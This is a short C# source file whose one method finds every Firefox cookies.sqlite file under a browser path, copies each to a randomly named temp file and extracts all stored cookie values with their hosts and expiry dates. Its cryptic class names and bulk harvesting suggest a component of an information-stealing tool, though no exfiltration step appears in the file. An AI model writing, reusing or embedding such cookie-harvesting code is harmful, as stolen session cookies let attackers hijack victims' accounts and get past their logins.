using System;
using System.Collections.Generic;
using System.IO;
using System.Threading.Tasks;

namespace SHARP
{
    internal class GBRWSR
    {
        public static async Task<CookieFormat[]> GetCookies(string BrowserPath)
        {
            var cookies = new List<CookieFormat>();

            string[] cookiesFilePaths = await Task.Run(() =>
                    Directory.GetFiles(BrowserPath, "cookies.sqlite", SearchOption.AllDirectories));
            foreach (string cookiesFilePath in cookiesFilePaths)
            {

                try
                {
                retry:
                    string tempCookiesFilePath = Path.Combine(Path.GetTempPath(), BRWSR.GenerateRandomString(15));
                    if (File.Exists(tempCookiesFilePath)) goto retry;

                    File.Copy(cookiesFilePath, tempCookiesFilePath);

                    SQLiteHandler handler = new SQLiteHandler(tempCookiesFilePath);

                    if (!handler.ReadTable("moz_cookies"))
                        continue;

                    for (int i = 0; i < handler.GetRowCount(); i++)
                    {
                        string host = handler.GetValue(i, "host");
                        string name = handler.GetValue(i, "name");
                        string path = handler.GetValue(i, "path");
                        string cookie = handler.GetValue(i, "value");
                        string expiry = handler.GetValue(i, "expiry");

                        if (!string.IsNullOrWhiteSpace(host) && !string.IsNullOrWhiteSpace(name) && !(cookie is null) &&
                            cookie.Length > 0)
                            cookies.Add(new CookieFormat(host, name, path, cookie, expiry));
                    }

                    File.Delete(tempCookiesFilePath);
                }
                catch (Exception e)
                {
                    Console.WriteLine(e);
                }
            }


            return cookies.ToArray();
        }
    }
}
